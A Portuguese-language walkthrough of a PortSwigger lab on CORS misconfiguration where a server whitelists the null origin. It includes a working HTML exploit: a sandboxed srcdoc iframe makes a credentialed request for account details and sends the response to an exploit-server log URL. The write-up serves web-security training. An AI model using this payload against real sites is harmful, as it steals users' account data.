# Lab 02 — CORS Vulnerability with Trusted Null Origin

**Nível:** Apprentice
**URL:** https://portswigger.net/web-security/cors/lab-null-origin-whitelisted-attack
**Categoria:** CORS

## Objetivo

Explorar whitelist de origem `null` usando iframe sandboxed para roubar dados sensíveis.

## Vulnerabilidade

O servidor aceita `Origin: null` e responde com `Access-Control-Allow-Origin: null` e `Access-Control-Allow-Credentials: true`. Iframes sandboxed geram requisições com origin nula, contornando a SOP. A origem `null` nunca deveria estar em uma whitelist de produção.

**Verificação:**
```http
GET /accountDetails
Origin: null

→

Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

## Passos para resolver

1. Testar com `Origin: null` no Burp para confirmar vulnerabilidade
2. Montar exploit com iframe sandboxed usando `srcdoc`
3. Hospedar no exploit server e entregar à vítima
4. Verificar log do exploit server para recuperar os dados exfiltrados

## Exploit / Payload

```html
<html>
  <body>
    <!--
      iframe sandbox gera requisições com Origin: null
      allow-scripts: necessário para executar o script interno
      allow-top-navigation: necessário para redirecionar ao log
      allow-forms: boa prática de mínimo privilégio
    -->
    <iframe sandbox="allow-scripts allow-top-navigation allow-forms"
            srcdoc="<script>
      var req = new XMLHttpRequest();

      req.onload = function() {
        location = 'https://SEU-EXPLOIT-SERVER-ID.exploit-server.net/log?key='
                   + encodeURIComponent(this.responseText);
      };

      req.open('GET', 'https://SEU-LAB-ID.web-security-academy.net/accountDetails', true);
      req.withCredentials = true;
      req.send();
    </script>">
    </iframe>
  </body>
</html>
```

## Por que funciona

O navegador envia `Origin: null` em situações específicas: iframes sandboxed, iframes com `srcdoc`, requisições de arquivos locais (`file://`) e redirecionamentos cross-origin. O `srcdoc` com `sandbox` garante que o código execute em uma origem opaca, que o navegador representa como `null`. Como o servidor incorretamente whitelistou `null`, ele aceita a requisição e responde com `Access-Control-Allow-Origin: null` e `Access-Control-Allow-Credentials: true`. O script interno ao iframe consegue então fazer a requisição autenticada e ler a resposta, exfiltrando os dados sensíveis da vítima.
